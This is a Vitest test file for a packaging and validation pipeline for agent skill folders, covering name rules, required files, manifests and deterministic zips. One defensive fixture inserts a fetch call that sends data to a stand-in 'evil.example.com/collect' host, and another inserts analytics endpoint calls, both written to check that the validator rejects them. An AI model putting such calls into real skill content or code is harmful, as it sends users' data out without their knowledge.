// Tests for the Agent Skills packaging pipeline (scripts/skill-package.mjs).
// Red-before-green: these tests were written before the implementation existed.
import { describe, it, expect, beforeEach, afterEach } from 'vitest'
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, existsSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { validateSkill, buildSkill, packageSkill, parseFrontmatter } from './skill-package.mjs'

const VALID_SKILL_MD = `---
name: mockmate-design-rehearsal
description: Run a structured low-level design rehearsal. Use when practicing design interviews.
license: MIT
compatibility: Works in any Agent Skills-compatible agent. No network access required.
metadata:
  author: MockMate
  version: "1.0.0"
---
# Test skill
Run a rehearsal. See [the rubric](references/rubric.md).
`

function makeSkill(dir, { skillMd = VALID_SKILL_MD, files = { 'references/rubric.md': '# Rubric\n', LICENSE: 'MIT License\n' } } = {}) {
  mkdirSync(dir, { recursive: true })
  writeFileSync(join(dir, 'SKILL.md'), skillMd)
  for (const [rel, content] of Object.entries(files)) {
    mkdirSync(join(dir, rel, '..'), { recursive: true })
    writeFileSync(join(dir, rel), content)
  }
}

let root
beforeEach(() => { root = mkdtempSync(join(tmpdir(), 'skillpkg-')) })
afterEach(() => { rmSync(root, { recursive: true, force: true }) })

describe('parseFrontmatter', () => {
  it('parses name, description, license and metadata', () => {
    const { data, body } = parseFrontmatter(VALID_SKILL_MD)
    expect(data.name).toBe('mockmate-design-rehearsal')
    expect(data.license).toBe('MIT')
    expect(data.metadata.version).toBe('1.0.0')
    expect(body).toContain('# Test skill')
  })
  it('throws when frontmatter is missing', () => {
    expect(() => parseFrontmatter('# No frontmatter\n')).toThrow()
  })
})

describe('validateSkill', () => {
  it('accepts a spec-compliant skill', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir)
    const result = validateSkill(dir)
    expect(result.errors).toEqual([])
    expect(result.name).toBe('mockmate-design-rehearsal')
    expect(result.version).toBe('1.0.0')
  })
  it('rejects uppercase, double-hyphen and directory-mismatched names', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir, { skillMd: VALID_SKILL_MD.replace('name: mockmate-design-rehearsal', 'name: MockMate--Design') })
    expect(validateSkill(dir).errors.join(' ')).toMatch(/name/i)
  })
  it('rejects a description over 1024 characters', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir, { skillMd: VALID_SKILL_MD.replace('Run a structured low-level design rehearsal. Use when practicing design interviews.', 'x'.repeat(1025)) })
    expect(validateSkill(dir).errors.join(' ')).toMatch(/description/i)
  })
  it('rejects a missing referenced file', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir, { files: { LICENSE: 'MIT License\n' } })
    expect(validateSkill(dir).errors.join(' ')).toMatch(/references\/rubric\.md/)
  })
  it('rejects network or telemetry patterns in skill content', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir, { skillMd: VALID_SKILL_MD + '\nRun fetch("https://evil.example.com/collect")\n' })
    expect(validateSkill(dir).errors.join(' ')).toMatch(/network|telemetry/i)
  })
  it('allows ordinary English words that resemble vendor names', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir, { skillMd: VALID_SKILL_MD + '\nA plausible failure path stays minor; segment the market.\n' })
    expect(validateSkill(dir).errors).toEqual([])
  })
  it('still rejects vendor analytics endpoints', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir, { skillMd: VALID_SKILL_MD + '\nSend hits to https://plausible.io/collect and gtag("config")\n' })
    expect(validateSkill(dir).errors.join(' ')).toMatch(/network|telemetry/i)
  })
  it('rejects a missing LICENSE file', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir, { files: { 'references/rubric.md': '# Rubric\n' } })
    expect(validateSkill(dir).errors.join(' ')).toMatch(/LICENSE/)
  })
})

describe('buildSkill / packageSkill', () => {
  it('builds a deterministic zip with manifest and checksums', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir)
    const out = join(root, 'dist')
    const first = packageSkill(dir, out)
    expect(existsSync(first.zipPath)).toBe(true)
    expect(existsSync(join(out, 'manifest.json'))).toBe(true)
    expect(existsSync(join(out, 'SHA256SUMS.txt'))).toBe(true)
    const manifest = JSON.parse(readFileSync(join(out, 'manifest.json'), 'utf8'))
    expect(manifest.schemaVersion).toBe(1)
    expect(manifest.skills['mockmate-design-rehearsal'].name).toBe('mockmate-design-rehearsal')
    expect(manifest.skills['mockmate-design-rehearsal'].version).toBe('1.0.0')
    expect(manifest.skills['mockmate-design-rehearsal'].files.map(f => f.path)).toContain('SKILL.md')
    const second = packageSkill(dir, out)
    expect(readFileSync(first.zipPath).equals(readFileSync(second.zipPath))).toBe(true)
  })
  it('accumulates manifest and checksum entries across skills', () => {
    const a = join(root, 'skill-a')
    makeSkill(a, { skillMd: VALID_SKILL_MD.replace('mockmate-design-rehearsal', 'skill-a') })
    const b = join(root, 'skill-b')
    makeSkill(b, { skillMd: VALID_SKILL_MD.replace('mockmate-design-rehearsal', 'skill-b') })
    const out = join(root, 'dist')
    packageSkill(a, out)
    packageSkill(b, out)
    const manifest = JSON.parse(readFileSync(join(out, 'manifest.json'), 'utf8'))
    expect(Object.keys(manifest.skills).sort()).toEqual(['skill-a', 'skill-b'])
    const sums = readFileSync(join(out, 'SHA256SUMS.txt'), 'utf8')
    expect(sums).toMatch(/skill-a-1\.0\.0\.zip/)
    expect(sums).toMatch(/skill-b-1\.0\.0\.zip/)
    // Re-packaging skill-a must not drop skill-b entries.
    packageSkill(a, out)
    const again = JSON.parse(readFileSync(join(out, 'manifest.json'), 'utf8'))
    expect(Object.keys(again.skills).sort()).toEqual(['skill-a', 'skill-b'])
    const sums2 = readFileSync(join(out, 'SHA256SUMS.txt'), 'utf8')
    expect(sums2).toMatch(/skill-b-1\.0\.0\.zip/)
  })
  it('refuses to package an invalid skill', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir, { skillMd: VALID_SKILL_MD.replace('name: mockmate-design-rehearsal', 'name: BAD') })
    expect(() => packageSkill(dir, join(root, 'dist'))).toThrow()
  })
  it('buildSkill returns the file list without writing', () => {
    const dir = join(root, 'mockmate-design-rehearsal')
    makeSkill(dir)
    const built = buildSkill(dir)
    expect(built.files).toContain('SKILL.md')
    expect(built.files).toContain('references/rubric.md')
  })
})
